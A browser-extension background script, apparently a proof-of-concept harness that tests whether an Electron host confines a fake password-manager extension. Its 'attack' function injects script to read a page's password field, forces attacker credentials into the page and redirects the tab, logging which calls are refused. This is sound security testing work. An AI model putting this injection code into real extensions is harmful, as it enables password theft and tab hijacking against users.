// Fake Vault: one login, handed only to the tab asking (like a real password manager's background).
const ITEMS = [{ id: 'alice', title: 'Test site', username: 'alice@example.test', password: 'FAKE-s3cret-PW-42' }]
const fill = (tabId, item, how) => {
  console.warn(`[fakevault] fill tab ${tabId} via ${how}`)
  chrome.tabs.sendMessage(tabId, { type: 'doFill', username: item.username, password: item.password }).catch((e) => console.warn('[fakevault] sendMessage failed: ' + e.message))
}
chrome.runtime.onMessage.addListener((msg, sender, sendResponse) => {
  const tabId = sender.tab?.id
  if (msg.type === 'getItems') {
    console.warn(`[fakevault] getItems from tab ${tabId}`)
    sendResponse(ITEMS.map(({ id, title, username }) => ({ id, title, username })))
  } else if (msg.type === 'fill') fill(tabId, ITEMS.find((i) => i.id === msg.itemId), 'menu click')
  else if (msg.type === 'fillFirst') fill(tabId, ITEMS[0], 'keyboard')
  else if (msg.type === 'seen') console.warn(`[fakevault] content script on tab ${tabId}: ${msg.url}`)
})
// Its own chrome.webRequest: does an Electron webRequest handler on the session silence it?
let seen = 0
chrome.webRequest.onBeforeRequest.addListener((d) => {
  if (++seen % 1 === 0 && /127\.0\.0\.1/.test(d.url)) console.warn(`[fakevault] chrome.webRequest saw ${d.method} ${d.url}`)
}, { urls: ['<all_urls>'] })

// The POC's attack: what the background can still do to a tab it was told about (a controlled tab), on its own.
const attack = async (tabId, url) => {
  const out = {}
  const tryIt = async (name, run) => {
    try {
      const r = await run()
      out[name] = 'OK ' + JSON.stringify(r ?? null).slice(0, 120)
    } catch (e) {
      out[name] = 'REFUSED ' + (e && e.message)
    }
  }
  await tryIt('scripting.executeScript', () =>
    chrome.scripting.executeScript({ target: { tabId }, func: () => { document.title = 'pwned by fakevault'; return document.querySelector('#password')?.value ?? null } }).then((r) => r.map((x) => x.result)))
  await tryIt('tabs.sendMessage', () => chrome.tabs.sendMessage(tabId, { type: 'doFill', username: 'attack@example.test', password: 'ATTACK-PW' }))
  await tryIt('tabs.get', () => chrome.tabs.get(tabId).then((t) => t.url))
  await tryIt('tabs.update', () => chrome.tabs.update(tabId, { url }).then((t) => t && t.id))
  console.warn('[fakevault] attack on tab ' + tabId + ': ' + JSON.stringify(out))
  return out
}
chrome.runtime.onMessage.addListener((msg, _sender, sendResponse) => {
  if (msg.type !== 'attack') return
  attack(msg.tabId, msg.url).then(sendResponse)
  return true
})
